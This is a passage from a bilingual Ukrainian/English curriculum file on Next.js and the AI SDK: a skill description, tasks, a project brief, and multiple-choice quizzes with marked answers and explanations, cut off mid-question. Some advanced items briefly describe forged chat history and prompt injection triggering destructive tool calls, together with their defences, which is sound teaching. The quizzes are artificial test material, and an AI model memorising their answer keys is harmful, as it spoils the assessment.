  en: Call `updateTag('conversations')` so the tag expires immediately
- [ ] uk: Повторити `revalidateTag` у `setTimeout` через кілька секунд після дії
  en: Repeat `revalidateTag` in a `setTimeout` a few seconds after the action
- [ ] uk: Перенести інвалідацію в proxy, бо він виконується перед кожним запитом
  en: Move the invalidation into the proxy, since it runs before every request
- [ ] uk: Вимкнути кеш для всього застосунку в `next.config` і читати базу щоразу
  en: Disable caching for the whole app in `next.config` and hit the database every time

why.uk: `revalidateTag` з профілем `'max'` працює як stale-while-revalidate: віддає старе й оновлює у фоні. `updateTag` створений для read-your-own-writes і доступний лише в Server Actions.
why.en: `revalidateTag` with the `'max'` profile works as stale-while-revalidate: it serves stale data and refreshes in the background. `updateTag` is built for read-your-own-writes and is available only in Server Actions.

#### 7

uk: У Server Component оголошено inline Server Action, що використовує змінну `apiKey`, прочитану в тілі компонента. Чим це ризиковано?
en: A Server Component declares an inline Server Action that uses an `apiKey` variable read in the component body. Why is this risky?

- [ ] uk: Ризику немає: inline-дії ніколи не передають на клієнт жодних даних із замикання
  en: There is no risk: inline actions never send any closure data to the client at all
- [ ] uk: `apiKey` стане частиною URL дії й осяде в логах проксі та CDN у відкритому вигляді
  en: `apiKey` becomes part of the action URL and lands in proxy and CDN logs in plain text
- [ ] uk: Компонент стане клієнтським, і весь його код разом з ключем потрапить у bundle
  en: The component becomes a client component, and all its code, key included, goes into the bundle
- [x] uk: Захоплені змінні їдуть на клієнт і назад (зашифровані); ключ читайте в самій дії
  en: Captured variables travel to the client and back (encrypted); read the key inside the action

why.uk: Next.js шифрує змінні замикання, але документація радить не покладатися лише на це. Секрет, прочитаний усередині дії чи в `server-only` модулі, взагалі не залишає сервер.
why.en: Next.js encrypts closed-over variables, but the docs advise against relying on that alone. A secret read inside the action or in a `server-only` module never leaves the server at all.

#### 8

uk: Команда хоче поставити `export const runtime = 'edge'` на Route Handler чату, щоб «було швидше». Handler пише історію через драйвер `pg` і використовує Node SDK провайдера. Що відповісти?
en: The team wants to set `export const runtime = 'edge'` on the chat Route Handler "to make it faster". The handler writes history through the `pg` driver and uses the provider's Node SDK. What do you answer?

- [ ] uk: Edge обовʼязковий для стрімінгу, тож інакше відповідь прийде одним шматком
  en: Edge is required for streaming, otherwise the response arrives in one piece
- [x] uk: Лишити Node.js runtime: в edge немає повних Node API, а стрімінг працює й так
  en: Keep the Node.js runtime: edge lacks full Node APIs, and streaming works anyway
- [ ] uk: Перейти на edge і замінити `pg` на `fs`, бо файлова система там доступна
  en: Switch to edge and replace `pg` with `fs`, since the file system is available there
- [ ] uk: Edge знімає ліміт часу виконання, тож довгі відповіді моделі ніколи не обріжуться
  en: Edge removes the execution time limit, so long model responses are never cut off

why.uk: Node.js — runtime за замовчуванням, і в ньому працюють драйвери баз та Node SDK. Затримку відповіді моделі визначає сам провайдер, тож edge тут мало що дає, а сумісність ламає. До того ж у Next.js 16 `runtime = 'edge'` у конфігурації сегмента позначено як deprecated.
why.en: Node.js is the default runtime, and database drivers and Node SDKs work in it. The model's latency is set by the provider, so edge gains little here and breaks compatibility. Also, Next.js 16 marks `runtime = 'edge'` in the route segment config as deprecated.

#### 9

uk: Server Component читає рядок `user` з бази й передає його цілим у Client Component `<Profile user={user} />`, який показує лише імʼя. Що тут не так?
en: A Server Component reads a `user` row from the database and passes it whole to a Client Component `<Profile user={user} />` that shows only the name. What is wrong here?

- [ ] uk: Нічого: Next.js сам відфільтрує й передасть Client Component лише ті поля, які він рендерить
  en: Nothing: Next.js filters the props and sends the Client Component only the fields it renders
- [ ] uk: Великий prop сповільнить гідрацію сторінки, але безпеці застосунку це ніяк не шкодить
  en: A large prop slows down page hydration, but it does no harm to the app's security at all
- [ ] uk: Рядок з бази не серіалізується, тож сторінка впаде з помилкою ще під час рендеру
  en: A database row is not serializable, so the page fails with an error during rendering
- [x] uk: Усі поля, навіть приватні, йдуть у RSC payload; передавайте DTO лише з потрібним
  en: Every field, private ones too, goes into the RSC payload; pass a DTO with just what is needed

why.uk: Props Client Component повністю потрапляють у відповідь, яку бачить браузер. Data Access Layer має повертати мінімальні DTO, а не сирі записи з бази.
why.en: A Client Component's props go into the response the browser sees, in full. A Data Access Layer should return minimal DTOs, not raw database rows.

#### 10

uk: Після відповіді моделі Route Handler пише usage у сервіс аналітики, і це додає до відповіді 300 мс. Записи не критичні. Що зробити в Next.js?
en: After the model responds, a Route Handler writes usage to an analytics service, and that adds 300 ms to the response. The records are not critical. What do you do in Next.js?

- [x] uk: Обгорнути запис в `after()`, щоб він виконався після відповіді
  en: Wrap the write in `after()` so it runs after the response is sent
- [ ] uk: Викликати запис без `await`, бо serverless гарантує завершення promise
  en: Call the write without `await`, since serverless guarantees the promise finishes
- [ ] uk: Перенести запис у `useEffect` на клієнті після отримання відповіді
  en: Move the write into a `useEffect` on the client once the response arrives
- [ ] uk: Перенести запис у proxy, бо він працює паралельно з handler
  en: Move the write into the proxy, because it runs in parallel with the handler

why.uk: `after()` планує роботу після відповіді й на serverless продовжує життя функції через `waitUntil`. Promise без `await` там може обірватися разом з функцією. Для критичних записів `after()` не підходить, бо він best-effort.
why.en: `after()` schedules work after the response and on serverless keeps the function alive through `waitUntil`. A promise without `await` may be cut off along with the function there. For critical writes `after()` is not enough, as it is best-effort.

## Skill: ai-sdk-ui

uk: AI SDK і generative UI
en: AI SDK and generative UI
requires: nextjs, llm-apis, tool-calling

### Description

uk: AI SDK як шар над провайдерами в TypeScript. AI SDK Core: `generateText` і `streamText`, structured output за Zod-схемою, tools з `inputSchema` і `execute`, багатокрокові tool loops з обмеженням через `stopWhen`. AI SDK UI: hook `useChat`, повідомлення як `UIMessage` з типізованими `parts` (текст, tool calls, джерела, reasoning), stream protocol між Route Handler і клієнтом. Generative UI: рендер tool calls за станом (вхід стрімиться, вхід готовий, результат, помилка) як React-компонентів і підтвердження небезпечних дій користувачем. Зупинка й повтор генерації, стани помилок, збереження історії, облік usage на повідомлення та зміна провайдера без змін UI. Завдання орієнтовані на AI SDK v7 (`inputSchema`, `stopWhen` з `isStepCount`, `UIMessage`, вбудоване підтвердження викликів tools через `toolApproval`); між мажорними версіями API змінюється, тож звіряйтеся з документацією актуальної версії.
en: The AI SDK as a provider layer in TypeScript. AI SDK Core: `generateText` and `streamText`, structured output with a Zod schema, tools with `inputSchema` and `execute`, multi-step tool loops capped with `stopWhen`. AI SDK UI: the `useChat` hook, messages as `UIMessage` with typed `parts` (text, tool calls, sources, reasoning), the stream protocol between a Route Handler and the client. Generative UI: rendering tool calls by state (input streaming, input ready, output, error) as React components, and user confirmation of dangerous actions. Stopping and regenerating, error states, persisting history, usage tracking per message and switching providers without UI changes. The tasks target AI SDK v7 (`inputSchema`, `stopWhen` with `isStepCount`, `UIMessage`, built-in tool approval via `toolApproval`); the API changes between major versions, so check the docs for the current version.

### Sources

- [AI SDK documentation](https://ai-sdk.dev/docs/introduction)
- [AI SDK UI: Chatbot](https://ai-sdk.dev/docs/ai-sdk-ui/chatbot)
- [AI SDK UI: Chatbot Tool Usage](https://ai-sdk.dev/docs/ai-sdk-ui/chatbot-tool-usage)
- [AI SDK Core: Tool Calling](https://ai-sdk.dev/docs/ai-sdk-core/tools-and-tool-calling)
- [AI SDK UI: Stream Protocols](https://ai-sdk.dev/docs/ai-sdk-ui/stream-protocol)
- [Google PAIR: People + AI Guidebook](https://pair.withgoogle.com/guidebook/)

### Tasks

- uk: Зробити базовий чат: Route Handler зі `streamText`, `useChat` на клієнті з рендером кожного типу `parts`, кнопкою зупинки та показом помилки. (Платний API, < $0.01.)
  en: Build a basic chat: a Route Handler with `streamText`, `useChat` on the client rendering every kind of `parts`, a stop button and an error display. (Paid API, < $0.01.)
- uk: Додати серверний tool `searchDocs` з Zod `inputSchema` `{ query }`, що шукає за ключовими словами в масиві з 20 сторінок документації FastAPI (Markdown), скопійованих у репозиторій, обмежити tool loop `stopWhen: isStepCount(5)` і показувати в UI стан кожного tool call; перевірити на питанні, що потребує двох пошуків.
  en: Add a server-side `searchDocs` tool with a Zod `inputSchema` `{ query }` that does keyword search over an array of 20 FastAPI docs pages (Markdown) copied into the repo, cap the tool loop with `stopWhen: isStepCount(5)`, and show the state of every tool call in the UI. Test it on a question that needs two searches.
- uk: Generative UI: tool `showOrders` повертає 15 замовлень, експортованих з бази CRM Assistant з проєкту tool-calling (або з JSON-фікстури з тими самими колонками: id, клієнт, сума, статус), результат рендерити компонентом-таблицею замість JSON, а поки вхід tool стрімиться (`input-streaming`) показувати skeleton.
  en: Generative UI: a `showOrders` tool returns 15 orders exported from the tool-calling project's CRM Assistant database (or from a JSON fixture with the same columns: id, customer, amount, status). Render its result as a table component instead of JSON, and show a skeleton while the tool input is streaming (`input-streaming`).
- uk: Додати tool з підтвердженням (наприклад, надіслати лист): модель пропонує дію, користувач підтверджує чи відхиляє в UI, і результат повертається моделі. (Платний API, < $0.01.)
  en: Add a tool that needs confirmation (for example, sending an email): the model proposes the action, the user approves or declines in the UI, and the result goes back to the model. (Paid API, < $0.01.)
- uk: Зберігати розмову в PostgreSQL після завершення відповіді, відновлювати чат за `id` і реалізувати regenerate останньої відповіді. (Платний API, < $0.01.)
  en: Save the conversation to PostgreSQL when an answer finishes, restore a chat by `id` and implement regenerating the last answer. (Paid API, < $0.01.)
- uk: Обирати провайдера (Anthropic або OpenAI) змінною середовища без змін у UI-коді, а в `onFinish` записувати в таблицю PostgreSQL `message_usage` input/output токени і вартість за цінами з конфіг-файлу; перевірити, що після перемикання провайдера рядки пишуться з новою моделлю. (Платні API-ключі обох провайдерів, < $0.1.)
  en: Choose the provider (Anthropic or OpenAI) with an environment variable and no UI code changes. In `onFinish`, write input/output tokens and cost (using prices from a config file) to a PostgreSQL `message_usage` table, and check that rows carry the new model after switching providers. (Paid API keys for both providers, < $0.1.)

### Project

uk: AI-асистент для внутрішніх операцій на Next.js з AI SDK над замовленнями з бази CRM Assistant з навички tool-calling (або JSON-fixture з колонками id, customer, amount, status) і 20 сторінками документації FastAPI з Task 2: (1) streaming-чат з історією, що зберігається в PostgreSQL і відновлюється за id чату, із зупинкою та regenerate; (2) щонайменше 4 tools з Zod-схемами — read-only `searchDocs` і `showOrders` та `sendEmail` і `cancelOrder`, що змінюють дані, — результати яких рендеряться як компоненти (skeleton під час streaming вхідних даних, таблиця замовлень); (3) tools, що змінюють дані, виконуються лише після підтвердження користувачем в UI і перевірки прав на сервері (ролі viewer і operator, змінювати дані може лише operator); (4) вхідні та вихідні токени і вартість кожного повідомлення в таблиці `message_usage`, провайдер (Anthropic або OpenAI) обирається змінною середовища, а eval на 30+ кейсах (кожен tool і відповіді без tool) показує, що модель обирає очікуваний tool щонайменше у 90% кейсів. (Платні API-ключі Anthropic і OpenAI, ~$1.)
en: An internal operations AI assistant on Next.js with the AI SDK over the orders from the tool-calling skill's CRM Assistant database (or a JSON fixture with the columns id, customer, amount, status) and the 20 FastAPI docs pages from Task 2: (1) a streaming chat with history saved to PostgreSQL and restored by chat id, with stop and regenerate; (2) at least 4 tools with Zod schemas, read-only `searchDocs` and `showOrders` plus data-changing `sendEmail` and `cancelOrder`, whose results render as components (a skeleton while the input streams, an orders table); (3) data-changing tools run only after the user approves them in the UI and a server-side permission check (roles viewer and operator; only operator may change data); (4) input/output tokens and cost per message in a `message_usage` table, the provider (Anthropic or OpenAI) chosen by an environment variable, and an eval on 30+ cases (every tool and no-tool answers) where the model picks the expected tool in at least 90% of cases. (Paid API keys for Anthropic and OpenAI, ~$1.)

### Quiz: basic

#### 1

uk: Чому повідомлення в AI SDK UI складається з `parts`, а не з одного рядка `content`?
en: Why does a message in AI SDK UI consist of `parts` rather than a single `content` string?

- [ ] uk: Щоб довгі відповіді ділилися на сторінки
  en: So long answers are split into pages
- [x] uk: Одна відповідь містить текст, tool calls, джерела й reasoning у своєму порядку
  en: One answer holds text, tool calls, sources and reasoning in their own order
- [ ] uk: Щоб кожна частина зберігалася в окремій таблиці бази
  en: So every part is stored in a separate database table
- [ ] uk: Бо провайдери повертають текст частинами по 100 токенів, і кожна стає окремим part
  en: Because providers return text in 100-token chunks, and each chunk becomes a separate part

why.uk: Відповідь агента — це послідовність різних подій: текст, виклик tool, його результат, ще текст. Типізовані `parts` дають відрендерити кожну з них своїм компонентом у правильному порядку.
why.en: An agent answer is a sequence of different events: text, a tool call, its result, more text. Typed `parts` let each one render with its own component in the right order.

#### 2

uk: Що робить `stopWhen: isStepCount(5)` у `streamText` з tools?
en: What does `stopWhen: isStepCount(5)` do in `streamText` with tools?

- [ ] uk: Обмежує відповідь пʼятьма реченнями
  en: Limits the answer to five sentences
- [ ] uk: Дозволяє викликати не більше пʼяти tools паралельно
  en: Allows at most five tools to be called in parallel
- [x] uk: Зупиняє цикл «виклик tool → результат → модель» після пʼяти кроків
  en: Stops the "tool call → result → model" loop after five steps
- [ ] uk: Зупиняє стрім, якщо користувач не відповів на питання моделі за пʼять секунд
  en: Stops the stream if the user has not answered the model's question within five seconds

why.uk: Після виклику tool модель отримує результат і може викликати наступний. Ліміт кроків не дає циклу крутитися безкінечно й витрачати токени.
why.en: After a tool call the model gets the result and may call another tool. A step limit stops the loop from spinning forever and spending tokens.

#### 3

uk: Де має виконуватися `streamText`, якщо чат використовує `useChat`?
en: Where should `streamText` run if the chat uses `useChat`?

- [x] uk: На сервері, у Route Handler, який викликає `useChat`
  en: On the server, in a Route Handler that `useChat` calls
- [ ] uk: У браузері, прямо всередині компонента з `useChat`
  en: In the browser, right inside the component with `useChat`
- [ ] uk: У Service Worker, щоб працювало офлайн
  en: In a Service Worker, so it works offline
- [ ] uk: Під час збірки, з результатом у статичному HTML
  en: At build time, with the result in static HTML

why.uk: `streamText` використовує API-ключ провайдера, тож він працює лише на сервері. `useChat` надсилає повідомлення на endpoint і читає потік у форматі stream protocol.
why.en: `streamText` uses the provider API key, so it runs only on the server. `useChat` sends messages to the endpoint and reads the stream in the stream protocol format.

#### 4

uk: Навіщо tool в AI SDK описувати через Zod `inputSchema`?
en: Why describe an AI SDK tool with a Zod `inputSchema`?

- [ ] uk: Щоб tool виконувався в окремому процесі
  en: So the tool runs in a separate process
- [ ] uk: Щоб модель не могла викликати tool, доки користувач не підтвердить це в UI
  en: So the model can never call the tool without the user first confirming it in the UI
- [ ] uk: Щоб AI SDK кешував результати tool
  en: So the AI SDK caches the tool's results
- [x] uk: Схема описує параметри для моделі та валідує вхід перед `execute`
  en: The schema describes parameters to the model and validates input before `execute`

why.uk: Зі схеми генерується JSON Schema для моделі, а аргументи, які вона повернула, перевіряються перед викликом `execute`. В `execute` приходять уже типізовані дані.
why.en: The schema produces the JSON Schema sent to the model, and the arguments it returns are checked before `execute` is called. `execute` receives already typed data.

#### 5

uk: Користувач натиснув «Зупинити» під час генерації. Що має статися, щоб не витрачати токени дарма?
en: The user pressed "Stop" during generation. What should happen so tokens are not wasted?

- [ ] uk: Клієнт просто перестає показувати текст, а сервер дочитує відповідь
  en: The client just stops showing text while the server reads the rest of the answer
- [x] uk: `stop()` перериває запит, і сервер передає abort signal далі провайдеру
  en: `stop()` aborts the request, and the server passes the abort signal on to the provider
- [ ] uk: Сторінку треба перезавантажити, щоб закрити зʼєднання
  en: The page must be reloaded to close the connection
- [ ] uk: Нічого, бо провайдер сам бачить, що текст ніхто не читає
  en: Nothing, because the provider notices nobody reads the text

why.uk: Якщо abort не дійде до виклику провайдера, модель допише відповідь і її токени будуть оплачені. `streamText` приймає `abortSignal`, який треба взяти із запиту.
why.en: If the abort does not reach the provider call, the model finishes the answer and its tokens are billed. `streamText` accepts an `abortSignal`, which is taken from the request.

#### 6

uk: Яка головна причина брати AI SDK замість прямого SDK провайдера в Next.js-застосунку?
en: What is the main reason to use the AI SDK instead of a provider SDK directly in a Next.js app?

- [ ] uk: AI SDK дешевший, бо має знижки в провайдерів
  en: The AI SDK is cheaper because it has provider discounts
- [ ] uk: AI SDK робить відповіді моделі точнішими
  en: The AI SDK makes model answers more accurate
- [x] uk: Один інтерфейс для провайдерів і готовий stream protocol з UI hooks
  en: One interface for providers and a ready stream protocol with UI hooks
- [ ] uk: Без AI SDK провайдери взагалі не підтримують streaming відповіді в браузер
  en: Without the AI SDK providers do not support streaming the answer to the browser at all

why.uk: AI SDK не впливає на якість моделі, але знімає рутину: однаковий код для різних провайдерів, tools і structured output, а також протокол і hooks для streaming UI. Прямий SDK має сенс, коли потрібна функція провайдера, якої немає в AI SDK.
why.en: The AI SDK does not affect model quality, but it removes routine work: the same code for different providers, tools and structured output, plus a protocol and hooks for a streaming UI. A direct SDK makes sense when you need a provider feature the AI SDK lacks.

#### 7

uk: Tool `showWeather` має `execute` на сервері. У `message.parts` прийшов part `tool-showWeather` зі станом `input-streaming`. Що UI може показати в цей момент?
en: A `showWeather` tool has an `execute` on the server. A `tool-showWeather` part arrives in `message.parts` with the state `input-streaming`. What can the UI show at this moment?

- [ ] uk: Готовий результат tool, бо цей стан означає, що `execute` уже стрімить свій вихід клієнту
  en: The finished tool result, since this state means `execute` is already streaming its output to the client
- [x] uk: Skeleton або неповні аргументи з `part.input`, бо модель ще генерує вхід
  en: A skeleton or the incomplete arguments from `part.input`, as the model is still generating the input
- [ ] uk: Повідомлення про помилку, бо tool ще не отримав від моделі валідних аргументів
  en: An error message, because the tool has not yet received valid arguments from the model
- [ ] uk: Кнопки підтвердження, бо в цьому стані tool чекає на дозвіл користувача
  en: Confirmation buttons, because in this state the tool waits for the user's permission

why.uk: У стані `input-streaming` модель ще дописує аргументи, тож `part.input` неповний і не валідований. Після `input-available` викликається `execute`, а результат зʼявляється в стані `output-available`.
why.en: In the `input-streaming` state the model is still writing the arguments, so `part.input` is incomplete and not validated. After `input-available` the `execute` runs, and the result appears in the `output-available` state.

#### 8

uk: Tool `getLocation` не має `execute` на сервері: його виконує браузер. Як модель отримає результат?
en: A `getLocation` tool has no `execute` on the server: the browser runs it. How does the model get the result?

- [ ] uk: Route Handler тримає потік відкритим і чекає, поки браузер надішле результат у той самий запит
  en: The Route Handler keeps the stream open and waits for the browser to send the result into the same request
- [ ] uk: Браузер сам викликає провайдера з результатом, минаючи Route Handler, щоб заощадити запит
  en: The browser calls the provider itself with the result, bypassing the Route Handler to save a request
- [ ] uk: Модель передбачає результат сама, бо tool без `execute` описує лише формат відповіді
  en: The model predicts the result itself, since a tool without `execute` only describes the answer format
- [x] uk: Клієнт додає його через `addToolOutput`, і чат робить новий запит (`sendAutomaticallyWhen`)
  en: The client adds it with `addToolOutput`, and the chat sends a new request (`sendAutomaticallyWhen`)

why.uk: Серверний крок завершується на виклику tool без `execute`. Клієнт виконує tool в `onToolCall`, передає результат через `addToolOutput`, а `sendAutomaticallyWhen: lastAssistantMessageIsCompleteWithToolCalls` надсилає історію назад, і модель продовжує.
why.en: The server step ends at the call of a tool without `execute`. The client runs the tool in `onToolCall`, passes the result with `addToolOutput`, and `sendAutomaticallyWhen: lastAssistantMessageIsCompleteWithToolCalls` sends the history back so the model continues.

#### 9

uk: Модель має повернути 10 карток рецептів, і UI хоче показувати кожну картку, щойно вона повністю готова й перевірена схемою. Що використати в `streamText`?
en: The model must return 10 recipe cards, and the UI wants to show each card as soon as it is complete and checked against the schema. What do you use in `streamText`?

- [ ] uk: `Output.object` зі схемою масиву й рендер кожного обʼєкта з `partialOutputStream`
  en: `Output.object` with an array schema, rendering every object from `partialOutputStream`
- [x] uk: `Output.array({ element })` і `elementStream`, що дає лише готові валідні елементи
  en: `Output.array({ element })` with `elementStream` of complete, validated elements
- [ ] uk: `Output.choice` з десятьма варіантами, по одному на кожну картку рецепта
  en: `Output.choice` with ten options, one for each recipe card
- [ ] uk: Звичайний `textStream` і `JSON.parse` кожного chunk, бо chunk містить одну картку
  en: A plain `textStream` with `JSON.parse` on every chunk, since a chunk holds one card

why.uk: `elementStream` віддає кожен елемент масиву, лише коли він завершений і пройшов валідацію схемою елемента. `partialOutputStream` дає неперевірені часткові обʼєкти, тож картка зʼявилася б напівпорожньою.
why.en: `elementStream` emits each array element only once it is complete and has passed the element schema. `partialOutputStream` yields unvalidated partial objects, so a card would show up half-empty.

#### 10

uk: Користувач надіслав повідомлення, а перший токен ще не прийшов. Який `status` повертає `useChat`, щоб показати індикатор «думає»?
en: The user sent a message, and the first token has not arrived yet. Which `status` does `useChat` return, so you can show a "thinking" indicator?

- [ ] `ready`
- [ ] `streaming`
- [x] `submitted`
- [ ] `error`

why.uk: `submitted` означає, що запит надіслано, але потік ще не почався; `streaming` вмикається з першими даними, а `ready` — коли відповідь завершена і можна надсилати нове повідомлення.
why.en: `submitted` means the request was sent but the stream has not started; `streaming` begins with the first data, and `ready` means the answer is complete and a new message can be sent.

#### 11

uk: Під час стриму провайдер повернув помилку з внутрішніми деталями. Що за замовчуванням побачить клієнт `useChat`?
en: During the stream the provider returned an error with internal details. What does the `useChat` client see by default?

- [ ] uk: Повний текст помилки й stack trace, щоб розробник міг одразу її відлагодити
  en: The full error text and stack trace, so the developer can debug it right away
- [x] uk: Загальне замасковане повідомлення; що саме показати, вирішує серверний `onError`
  en: A generic masked message; a server-side `onError` decides what exactly to show
- [ ] uk: Нічого: потік просто зависає, доки браузер не закриє зʼєднання за timeout
  en: Nothing: the stream just hangs until the browser closes the connection on a timeout
- [ ] uk: HTTP 500 з оригінальним тілом відповіді провайдера замість потоку повідомлень
  en: An HTTP 500 with the provider's original response body instead of the message stream

why.uk: Помилки в потоці за замовчуванням маскуються («An error occurred.»), щоб не злити ключі, URL чи внутрішні деталі. У серверному `onError` помилку логують і повертають клієнту лише безпечний текст.
why.en: Stream errors are masked by default ("An error occurred.") so keys, URLs or internal details do not leak. In the server-side `onError` the error is logged and only a safe text goes to the client.

#### 12

uk: Під час RAG-пошуку треба показати статус «Шукаю в 3 документах…», а потім замінити його на «Знайдено 5 фрагментів» у тому самому місці. Як це зробити в AI SDK?
en: During a RAG search you want to show "Searching 3 documents…" and then replace it with "Found 5 chunks" in the same place. How do you do it in the AI SDK?

- [ ] uk: Дописувати статуси в текст відповіді моделі й вирізати їх на клієнті регулярним виразом
  en: Append the statuses to the model's answer text and strip them out on the client with a regex
- [ ] uk: Відкрити окремий SSE-endpoint для статусів і зшивати його з чатом за часом подій
  en: Open a separate SSE endpoint for statuses and merge it with the chat by event time
- [ ] uk: Класти статус у metadata повідомлення, бо вона оновлюється з кожним токеном
  en: Put the status into the message metadata, since metadata updates with every token
- [x] uk: Писати data part `data-status` з тим самим `id`, і клієнт оновить наявний part
  en: Write a `data-status` data part with the same `id`, and the client updates the existing part

why.uk: Custom data parts пишуть через `createUIMessageStream` (`writer.write`). Повторний запис з тим самим `id` клієнт зводить в один part, тож статус оновлюється на місці, а не дублюється.
why.en: Custom data parts are written with `createUIMessageStream` (`writer.write`). A repeated write with the same `id` is reconciled into one part on the client, so the status updates in place instead of duplicating.

#### 13

uk: Під кожною відповіддю треба показати модель і кількість токенів. Як передати ці дані із сервера?
en: Under every answer you want to show the model and the token count. How do you pass this data from the server?

- [x] uk: Через callback `messageMetadata`, а клієнт читає `message.metadata`
  en: Through the `messageMetadata` callback, and the client reads `message.metadata`
- [ ] uk: Дописати їх у кінець тексту відповіді й вирізати на клієнті перед рендером
  en: Append them to the end of the answer text and cut them out on the client before rendering
- [ ] uk: Порахувати токени на клієнті за довжиною тексту, бо сервер їх не знає
  en: Count the tokens on the client by text length, since the server does not know them
- [ ] uk: Віддати їх у заголовках відповіді Route Handler, бо `useChat` копіює заголовки в повідомлення
  en: Return them in the Route Handler's response headers, since `useChat` copies headers into the message

why.uk: Metadata описує повідомлення в цілому: її повертає callback `messageMetadata` (наприклад, на part `finish` з usage), і вона доступна як `message.metadata`. Заголовки йдуть ще до генерації, коли usage невідомий, і `useChat` їх у повідомлення не переносить.
why.en: Metadata describes the message as a whole: the `messageMetadata` callback returns it (for example, on the `finish` part with usage), and it is available as `message.metadata`. Headers go out before generation, when usage is unknown, and `useChat` does not copy them into messages.

#### 14

uk: Route Handler отримує від `useChat` масив `UIMessage`. Навіщо перед `streamText` викликати `convertToModelMessages`?
en: A Route Handler gets an array of `UIMessage` from `useChat`. Why call `convertToModelMessages` before `streamText`?

- [ ] uk: Щоб стиснути історію й обрізати старі повідомлення під context window моделі
  en: To compress the history and trim the oldest messages so they fit the model's context window
- [ ] uk: Щоб зашифрувати повідомлення, перш ніж вони підуть мережею до провайдера
  en: To encrypt the messages before they are sent on to the provider over the network
- [x] uk: `UIMessage` містить UI-дані (id, metadata, стани tools), а моделі потрібен інший формат
  en: A `UIMessage` keeps UI data (ids, metadata, tool states); the model needs another format
- [ ] uk: Щоб прибрати з історії всі tool calls, бо моделі не можна знову показувати результати tools
  en: To strip all tool calls from the history, since the model must not see tool results again

why.uk: `UIMessage` — формат для рендеру й збереження: parts зі станами, data parts, metadata. `convertToModelMessages` перетворює його на повідомлення, які розуміє модель, і відкидає суто UI-частини.
why.en: `UIMessage` is a format for rendering and storage: parts with states, data parts, metadata. `convertToModelMessages` turns it into messages the model understands and drops the UI-only parts.

#### 15

uk: Чому результат tool `showFlights` краще рендерити власним React-компонентом, а не просити модель згенерувати HTML?
en: Why render the result of a `showFlights` tool with your own React component rather than ask the model to generate HTML?

- [ ] uk: Моделі не вміють генерувати валідну розмітку HTML чи JSX
  en: Models cannot generate valid HTML or JSX markup
- [x] uk: Модель дає лише дані за схемою, а вигляд і безпеку контролює ваш код
  en: The model supplies only data by schema, and your code controls the look and safety
- [ ] uk: React-компонент дозволяє моделі самій змінювати стилі сторінки під час відповіді
  en: A React component lets the model change the page styles itself during the answer
- [ ] uk: HTML від моделі рендериться повільніше, бо браузер парсить його двічі
  en: HTML from the model renders more slowly, because the browser parses it twice

why.uk: Tool повертає типізовані дані, а компонент рендерить їх однаково й без виконання чужої розмітки. HTML від моделі — це ризик XSS і нестабільний вигляд, навіть коли модель пише його правильно.
why.en: The tool returns typed data, and the component renders it consistently without running foreign markup. HTML from the model is an XSS risk and an unstable look, even when the model writes it correctly.

### Quiz: advanced

#### 1

uk: `useChat` за замовчуванням надсилає на сервер усю історію повідомлень. Чому це ризик і як краще?
en: By default `useChat` sends the whole message history to the server. Why is this a risk, and what is better?

- [ ] uk: Історія може бути завеликою для одного HTTP-запиту; стискати її gzip на клієнті й розпаковувати в Route Handler
  en: The history may be too large for one HTTP request; compress it with gzip on the client and unpack it in the Route Handler
- [x] uk: Клієнт може підробити попередні відповіді чи результати tools; брати історію з бази за `id` чату й надсилати лише нове повідомлення
  en: The client can forge earlier answers or tool results; load history from the database by chat `id` and send only the new message
- [ ] uk: Провайдер відхиляє історію довшу за 10 повідомлень; обрізати її на клієнті до останніх десяти, а решту тримати в `localStorage`
  en: The provider rejects history longer than 10 messages; trim it on the client to the last ten and keep the rest in `localStorage`
- [ ] uk: Ризику немає, бо історію надсилає власний фронтенд
  en: There is no risk, because the history comes from your own frontend

why.uk: Усе, що приходить з браузера, контролює користувач: можна вставити фальшиві assistant- чи tool-повідомлення й обійти правила. Сервер має бути джерелом правди для історії, а від клієнта приймати лише нове повідомлення.
why.en: Everything from the browser is controlled by the user: they can insert fake assistant or tool messages and bypass the rules. The server should be the source of truth for history and accept only the new message from the client.

#### 2

uk: Tool `deleteRecords` має `execute` на сервері, і модель викликає його сама. Як зробити правильно?
en: A `deleteRecords` tool has an `execute` on the server, and the model calls it on its own. What is the right setup?

- [ ] uk: Дописати в system prompt «ніколи не видаляй без потреби»
  en: Add "never delete without a reason" to the system prompt
- [ ] uk: Залишити як є, бо модель викликає tools лише тоді, коли користувач прямо про це просить
  en: Leave it as is, because the model calls tools only when the user explicitly asks for it
- [ ] uk: Прибрати tool і просити модель згенерувати SQL для видалення
  en: Remove the tool and ask the model to generate the delete SQL
- [x] uk: Виконувати лише після підтвердження в UI і перевіряти права користувача на сервері
  en: Run it only after confirmation in the UI and check the user's permissions on the server

why.uk: Prompt не гарантує поведінки, а prompt injection у документах може спровокувати виклик. Підтвердження людиною й серверна перевірка прав незалежні від моделі, тож працюють навіть тоді, коли модель помилилася.
why.en: A prompt does not guarantee behaviour, and a prompt injection in documents can trigger the call. Human confirmation and a server-side permission check are independent of the model, so they hold even when the model is wrong.

#### 3

uk: Відповідь зберігається в базі в колбеку після завершення стриму. Користувач закриває вкладку посередині, і відповідь губиться. Що зробити?
en: An answer is saved to the database in a callback after the stream finishes. The user closes the tab midway, and the answer is lost. What do you do?

- [x] uk: Дочитувати потік моделі на сервері незалежно від клієнта й зберігати результат
  en: Consume the model stream on the server regardless of the client and save the result
- [ ] uk: Зберігати відповідь у `localStorage` і синхронізувати її пізніше
  en: Save the answer to `localStorage` and sync it later
- [ ] uk: Заборонити закривати вкладку через `beforeunload`, поки генерація відповіді ще триває
  en: Block closing the tab with `beforeunload` while the answer is still being generated
- [ ] uk: Вимкнути streaming, щоб відповідь приходила одним шматком
  en: Turn off streaming so the answer arrives in one piece

why.uk: Якщо збереження залежить від того, чи клієнт дочитав потік, обрив зʼєднання губить оплачену відповідь. Сервер має дочитати потік моделі сам (у AI SDK для цього є `consumeStream`), а клієнт після повернення завантажує її з бази або перепідключається до потоку. Це інший випадок, ніж натиснута «Зупинити».
why.en: If saving depends on the client reading the stream to the end, a dropped connection loses an answer that was paid for. The server should read the model stream itself (the AI SDK has `consumeStream` for this), and the client loads it from the database or reconnects to the stream when it returns. This is a different case from a pressed "Stop".

#### 4

uk: Відповідь моделі рендериться як Markdown з довільними посиланнями й картинками. Яка загроза найсерйозніша?
en: The model's answer renders as Markdown with arbitrary links and images. What is the most serious threat?

- [ ] uk: Картинки з чужих доменів сповільнюють рендер чату й можуть зламати верстку повідомлення
  en: Images from outside domains slow down chat rendering and can break the message layout
- [ ] uk: Markdown погано індексується пошуковими системами
  en: Markdown is poorly indexed by search engines
